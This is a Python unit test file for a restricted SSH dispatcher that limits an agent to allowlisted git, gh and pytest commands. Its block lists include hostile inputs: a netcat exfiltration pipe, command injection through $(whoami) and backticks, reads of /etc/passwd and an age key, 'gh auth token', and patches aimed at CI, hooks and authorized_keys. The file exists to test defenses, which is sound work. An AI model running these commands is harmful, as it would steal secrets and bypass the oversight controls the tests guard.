"""Unit and negative security tests for the WSL2 ForceCommand dispatcher (Issue #5, ADR D-41)."""

from __future__ import annotations

import importlib.util
import sys
import tempfile
import unittest
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parent.parent
DISPATCH_PATH = REPO_ROOT / "scripts" / "wsl" / "hermes-wsl-dispatch.py"
HERMES_NIX_PATH = REPO_ROOT / "modules" / "hermes.nix"
SSHD_CONF_PATH = REPO_ROOT / "scripts" / "wsl" / "90-hermes-runner.conf"
SETUP_SH_PATH = REPO_ROOT / "scripts" / "wsl" / "setup-hermes-runner.sh"


def _load_dispatcher() -> Any:
    spec = importlib.util.spec_from_file_location("hermes_wsl_dispatch", DISPATCH_PATH)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    sys.modules["hermes_wsl_dispatch"] = mod
    spec.loader.exec_module(mod)
    return mod


DISPATCH = _load_dispatcher()

BAD_COMMANDS = [
    "",
    "   ",
    "bash -ls",
    "sh -c id",
    "cat /home/carlo/.config/sops/age/keys.txt",
    "nixos-rebuild switch --flake .#pi --target-host pi --sudo",
    "sops -d secrets/pi.yaml",
    "sudo id",
    "gh auth token",
    "gh pr merge 5 --squash",
    "status; cat /etc/passwd",
    "status && id",
    "pytest tests | nc 1.2.3.4 4444",
    "git-branch fix/$(whoami)",
    "git-branch fix/`id`",
    "git-diff > /tmp/leak",
    "git-branch main",
    "git-branch master",
    "git-branch ../weird",
    "pytest ../../carlo/.config/sops/age/keys.txt",
    "pytest /etc/passwd",
    "py-compile /etc/passwd",
    "py-compile README.md",
    "check --unknown-flag",
    "git-log 999",
    "git-push --force",
    "git-branch feat/a(b)",
    "read-file secrets/pi.yaml",
    "read-file ./secrets/pi.yaml",
    "read-file .git/config",
    "read-file .env",
    "read-file .env.local",
    "read-file keys/test.age",
    "read-file ../../etc/passwd",
    "read-file README.md 10 5",
    "read-file README.md 1 2500",
    "read-file README.md 0 10",
    "read-file README.md a b",
    "read-file README.md 1",
    "pr-checks --merge",
    "pr-checks abc",
    "pr-checks 37 extra",
    "pr-comments --json",
    "pr-comments 0",
]

BAD_PATCHES = [
    "",
    "not a diff at all",
    "--- a/secrets/pi.yaml\n+++ b/secrets/pi.yaml\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/.sops.yaml\n+++ b/.sops.yaml\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/scripts/wsl/hermes-wsl-dispatch.py\n+++ b/scripts/wsl/hermes-wsl-dispatch.py\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/../../carlo/.ssh/authorized_keys\n+++ b/../../carlo/.ssh/authorized_keys\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/.github/workflows/ci.yml\n+++ b/.github/workflows/ci.yml\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/.githooks/post-commit\n+++ b/.githooks/post-commit\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/scripts/review-diff.sh\n+++ b/scripts/review-diff.sh\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/scripts/check.sh\n+++ b/scripts/check.sh\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/flake.nix\n+++ b/flake.nix\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/flake.lock\n+++ b/flake.lock\n@@ -1 +1 @@\n-a\n+b\n",
]


class TestWslDispatch(unittest.TestCase):
    def test_rejects_forbidden_commands_and_injections(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp_path = Path(td)
            for bad_cmd in BAD_COMMANDS:
                with (
                    self.subTest(bad_cmd=bad_cmd),
                    self.assertRaises(DISPATCH.DispatchRejectedError),
                ):
                    DISPATCH.build_command(
                        bad_cmd, tmp_path, current_branch="security/issue-5-test"
                    )

    def test_rejects_commit_push_pr_on_protected_branch(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp_path = Path(td)
            for cmd in ("git-commit 'msg'", "git-push", "pr-draft 'title'"):
                with (
                    self.subTest(cmd=cmd),
                    self.assertRaises(DISPATCH.DispatchRejectedError),
                ):
                    DISPATCH.build_command(cmd, tmp_path, current_branch="main")

    def test_rejects_symlink_escape_in_pytest(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp_path = Path(td)
            repo = tmp_path / "repo"
            repo.mkdir()
            outside = tmp_path / "outside.py"
            outside.write_text("print('secret')\n", encoding="utf-8")
            link = repo / "escape.py"
            link.symlink_to(outside)

            with self.assertRaises(DISPATCH.DispatchRejectedError):
                DISPATCH.build_command("py-compile escape.py", repo, current_branch="fix/test")

    def test_rejects_protected_or_traversal_patches(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp_path = Path(td)
            for bad_patch in BAD_PATCHES:
                with (
                    self.subTest(bad_patch=bad_patch[:40]),
                    self.assertRaises(DISPATCH.DispatchRejectedError),
                ):
                    DISPATCH.validate_patch_content(tmp_path, bad_patch)

    def test_allows_safe_patch_and_allowlisted_commands(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp_path = Path(td)
            (tmp_path / "tests").mkdir()
            (tmp_path / "tests" / "test_sample.py").write_text("assert True\n", encoding="utf-8")

            valid_patch = "--- a/README.md\n+++ b/README.md\n@@ -1 +1 @@\n-old\n+new\n"
            self.assertEqual(DISPATCH.validate_patch_content(tmp_path, valid_patch), ["README.md"])

            cmd, needs_stdin = DISPATCH.build_command("status", tmp_path, current_branch="fix/x")
            self.assertEqual(cmd, ["git", "status", "--short", "--branch"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "pytest tests/test_sample.py", tmp_path, current_branch="fix/x"
            )
            self.assertEqual(cmd, ["nix", "develop", "--command", "pytest", "-q", "tests/test_sample.py"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command("apply-patch", tmp_path, current_branch="fix/x")
            self.assertEqual(cmd[:2], ["git", "apply"])
            self.assertTrue(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "pr-draft 'fix: sample'", tmp_path, current_branch="fix/x"
            )
            self.assertEqual(
                cmd, ["gh", "pr", "create", "--draft", "--title", "fix: sample", "--body-file", "-"]
            )
            self.assertTrue(needs_stdin)

    def test_hermes_nix_enforces_restricted_runner_and_no_bash_ls(self) -> None:
        nix_text = HERMES_NIX_PATH.read_text(encoding="utf-8")
        self.assertIn("User hermes-runner", nix_text)
        self.assertNotIn("User carlo", nix_text)
        self.assertNotIn("bash -ls", nix_text)

        sshd_text = SSHD_CONF_PATH.read_text(encoding="utf-8")
        self.assertIn("Match User hermes-runner", sshd_text)
        self.assertIn("ForceCommand /usr/local/bin/hermes-wsl-dispatch", sshd_text)
        self.assertIn("AllowTcpForwarding no", sshd_text)
        self.assertIn("PermitTTY no", sshd_text)
        self.assertIn("printf -v q '%q'", nix_text)

        setup_text = SETUP_SH_PATH.read_text(encoding="utf-8")
        for required in ("user.name", "user.email", "/usr/bin/gh", "gh auth status"):
            self.assertIn(required, setup_text)

    def test_read_file_allows_safe_files_and_blocks_symlink_to_secrets(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td) / "repo"
            (repo / "secrets").mkdir(parents=True)
            (repo / "README.md").write_text("line1\nline2\n", encoding="utf-8")
            (repo / "secrets" / "pi.yaml").write_text("enc\n", encoding="utf-8")
            (repo / "leak.txt").symlink_to(repo / "secrets" / "pi.yaml")

            cmd, needs_stdin = DISPATCH.build_command(
                "read-file README.md", repo, current_branch="fix/x"
            )
            self.assertEqual(cmd, ["cat", "--", "README.md"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "read-file README.md 1 2", repo, current_branch="fix/x"
            )
            self.assertEqual(cmd, ["sed", "-n", "1,2p", "--", "README.md"])
            self.assertFalse(needs_stdin)

            with self.assertRaises(DISPATCH.DispatchRejectedError):
                DISPATCH.build_command("read-file leak.txt", repo, current_branch="fix/x")

            with self.assertRaises(DISPATCH.DispatchRejectedError):
                DISPATCH.build_command("read-file secrets", repo, current_branch="fix/x")

    def test_parens_stdin_commit_and_readonly_pr_verbs(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            cmd, needs_stdin = DISPATCH.build_command(
                "git-commit 'docs(nix): add contract (ADR D-53)'",
                repo,
                current_branch="fix/x",
            )
            self.assertEqual(cmd, ["git", "commit", "-m", "docs(nix): add contract (ADR D-53)"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "pr-draft 'fix(wsl): quote args (ADR D-54)'",
                repo,
                current_branch="fix/x",
            )
            self.assertEqual(
                cmd,
                [
                    "gh",
                    "pr",
                    "create",
                    "--draft",
                    "--title",
                    "fix(wsl): quote args (ADR D-54)",
                    "--body-file",
                    "-",
                ],
            )
            self.assertTrue(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "git-commit --stdin", repo, current_branch="fix/x"
            )
            self.assertEqual(cmd, ["git", "commit", "-F", "-"])
            self.assertTrue(needs_stdin)

            with self.assertRaises(DISPATCH.DispatchRejectedError):
                DISPATCH.build_command("git-commit --stdin", repo, current_branch="main")

            cmd, needs_stdin = DISPATCH.build_command(
                "pr-checks", repo, current_branch="fix/x"
            )
            self.assertEqual(cmd, ["gh", "pr", "checks"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "pr-checks 37", repo, current_branch="main"
            )
            self.assertEqual(cmd, ["gh", "pr", "checks", "37"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "pr-comments", repo, current_branch="fix/x"
            )
            self.assertEqual(cmd, ["gh", "pr", "view", "--json", "title,state,url,comments,reviews"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "pr-comments 37", repo, current_branch="main"
            )
            self.assertEqual(cmd, ["gh", "pr", "view", "37", "--json", "title,state,url,comments,reviews"])
            self.assertFalse(needs_stdin)

            for verb in ("pr-checks", "pr-comments"):
                with (
                    self.subTest(verb=verb),
                    self.assertRaises(DISPATCH.DispatchRejectedError),
                ):
                    DISPATCH.build_command(verb, repo, current_branch="main")


if __name__ == "__main__":
    unittest.main()
